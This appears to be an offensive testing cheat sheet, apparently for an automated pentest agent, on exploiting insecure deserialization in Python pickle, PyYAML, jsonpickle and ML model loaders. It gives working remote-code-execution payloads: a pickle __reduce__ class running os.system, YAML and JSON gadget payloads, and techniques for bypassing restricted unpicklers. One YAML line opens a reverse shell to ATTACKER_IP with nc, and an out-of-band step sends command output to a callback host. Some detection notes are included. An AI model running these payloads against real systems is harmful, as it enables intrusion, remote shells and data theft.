# Insecure Deserialization — Python

Signature: pickle protocol 4 → `80 04 95` / base64 `gASV` (text-form pickles show opcodes like
`c__builtin__`, `S'...'`, `lp0`); stack traces naming `pickle`, `_pickle`, or `yaml`.

## pickle

Sinks: `pickle.loads` / `cPickle.loads` / `_pickle.loads` / `jsonpickle.decode` / `pandas.read_pickle`.
`__reduce__` returns a `(callable, args)` tuple that fires on unpickling:
```python
import pickle, os, base64
class RCE:
    def __reduce__(self):
        return (os.system, ("id",))
        # variants: return (eval, ("__import__('os').system('id')",))
        #           return (os.popen, ("id",))  # capture output
print(base64.b64encode(pickle.dumps(RCE())).decode())
```
**Blind pickle** (no reflected output): pick an oracle before concluding it's inert: error-based (`__reduce__` → `eval` on a payload that raises with captured output), time-based (`os.system('sleep 5')`), or OOB (`urllib.request.urlopen('http://CALLBACK/'+out)`).

## PyYAML

Since PyYAML 6.0 `yaml.load()` **requires an explicit `Loader=` argument** — no
default at all — so any pre-6.0 `yaml.load()` without a Loader (or any call passing
`UnsafeLoader`/`FullLoader`/`Loader`) is a live sink, as is `yaml.unsafe_load()`
(and `FullLoader` for some tags). The `!!python/object/*`
tags instantiate/call arbitrary objects:
```yaml
# <LISTENER_PORT>: a port the harness allocated to you (assignment, or listener_request(purpose): shell / http / c2) — never a tool default
!!python/object/apply:os.system ["nc ATTACKER_IP <LISTENER_PORT> -e /bin/sh"]
!!python/object/apply:subprocess.Popen [["id"]]
!!python/object/new:subprocess.check_output [["ls","-ail"]]
```

## jsonpickle & friends

`jsonpickle.decode()` reconstructs arbitrary Python objects from JSON via a `py/object`/`py/reduce`
key — the same `__reduce__` mechanism wrapped in JSON, hiding in a normal-looking body:
```json
{"py/reduce": [{"py/type": "os.system"}, {"py/tuple": ["id"]}]}
```
Other unsafe reconstructors to fingerprint: `dill`, `shelve`, `marshal.loads` (bytecode),
`numpy.load(allow_pickle=True)`, and `pandas.read_pickle` — all route back to pickle semantics.

## Detection, restricted unpicklers, ML formats and signed-cookie sinks

- **Opcode inspection**: a blob or a model a target gave goes under `taken/` and is never loaded (rules/core.md §3). `python3 -m pickletools -a payload.bin` lists `GLOBAL`/`STACK_GLOBAL`/`REDUCE` opcodes, `picklescan -p file.pkl` the imports; a pickle that only builds primitives is inert. Capture a legitimate blob first, decode it, and identify the application's class names: the canary should reuse a class the app already imports.
- **Restricted unpicklers** (`Unpickler.find_class` allow-list) are bypassed through allowed globals that return callables (`getattr`, `builtins` aliases, an allowed module exposing `os`/`subprocess` references, `operator.attrgetter`/`itemgetter` chains). Record the allow-list code and test with a harmless callable pair (`builtins.len`) to learn which globals are admitted.
- **Where pickle hides**: Django sessions with the legacy `PickleSerializer` (removed from current Django; check the version), Flask/`itsdangerous` cookies serialising pickle with a leaked `SECRET_KEY`, Celery/RQ/Redis task payloads and caches (`pickle` content-type), `joblib.load`, `numpy.load(allow_pickle=True)`, `torch.load` (safe `weights_only` defaults only in newer PyTorch releases), `pandas.read_pickle`, scikit-learn/ML model uploads: model-file upload features are deserialization sinks even though no cookie is involved.
- **PyYAML**: `yaml.load` without `Loader` is rejected from 6.0; `FullLoader` had RCE bypasses fixed through 5.4 (CVE-2020-1747, CVE-2020-14343), so a pre-5.4 `FullLoader` is still a sink; `yaml.safe_load` is safe. `ruamel.yaml` `typ='unsafe'` is the analogue.
- **Canary**: `(urllib.request.urlopen, ('http://<CANARY>/<id>',))` via `__reduce__`, DNS-only preferred; time-based (`time.sleep(3)`) as the bounded blind proof. Never `os.system('id')` first.
